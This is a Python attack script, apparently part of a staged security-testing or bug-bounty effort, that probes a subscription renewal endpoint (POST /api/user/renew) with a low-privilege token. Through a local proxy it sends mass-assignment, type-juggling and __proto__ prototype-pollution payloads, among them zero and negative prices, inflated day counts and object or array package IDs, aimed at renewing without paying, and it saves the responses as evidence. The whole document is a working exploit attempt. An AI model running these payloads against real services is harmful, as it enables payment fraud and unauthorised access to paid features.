#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Phase25 probe 2: mass-assignment / type-juggling probes on POST /api/user/renew (low token, balance=0)."""
import json, os, sys, time
ROOT = os.path.abspath('.')
sys.path.insert(0, os.path.join(ROOT, "phase4"))
import bbr_client as bc
PROXY = "http://127.0.0.1:7897"
low = open(os.path.join(ROOT, "phase19/token_xk5520_p19.txt"), encoding="utf-8").read().strip()
EV = os.path.join(ROOT, "phase25", "evidence"); os.makedirs(EV, exist_ok=True)
OUT = os.path.join(EV, "p25_renew_mass_%s.json" % time.strftime("%Y%m%d_%H%M%S"))
log = {"ts": time.strftime("%Y-%m-%d %H:%M:%S"), "steps": []}
def call(name, body):
    r = bc.send("POST", "/api/user/renew", token=low, json_body=body, proxy=PROXY, timeout=25)
    raw = r.get("body") or b""
    try: j = json.loads(raw.decode("utf-8", "replace"))
    except Exception: j = raw[:300].decode("utf-8", "replace")
    log["steps"].append({"name": name, "body": body, "status": r.get("status"), "resp": j})
    print(name, "->", r.get("status"), json.dumps(j, ensure_ascii=False)[:300], flush=True)
    json.dump(log, open(OUT, "w", encoding="utf-8"), ensure_ascii=False, indent=1)
    time.sleep(1.6)
    return j

call("price0", {"packageId": "one_year", "price": 0})
call("price0_amount0_total0", {"packageId": "one_year", "price": 0, "amount": 0, "total": 0, "cost": 0, "payAmount": 0})
call("days9999", {"packageId": "one_year", "days": 9999})
call("packageId_obj", {"packageId": {"id": "one_year", "price": 0}})
call("packageId_arr", {"packageId": ["one_year"]})
call("negative_price", {"packageId": "one_year", "price": -888})
call("proto", {"packageId": "one_year", "__proto__": {"price": 0, "days": 9999}})
print("saved", OUT)
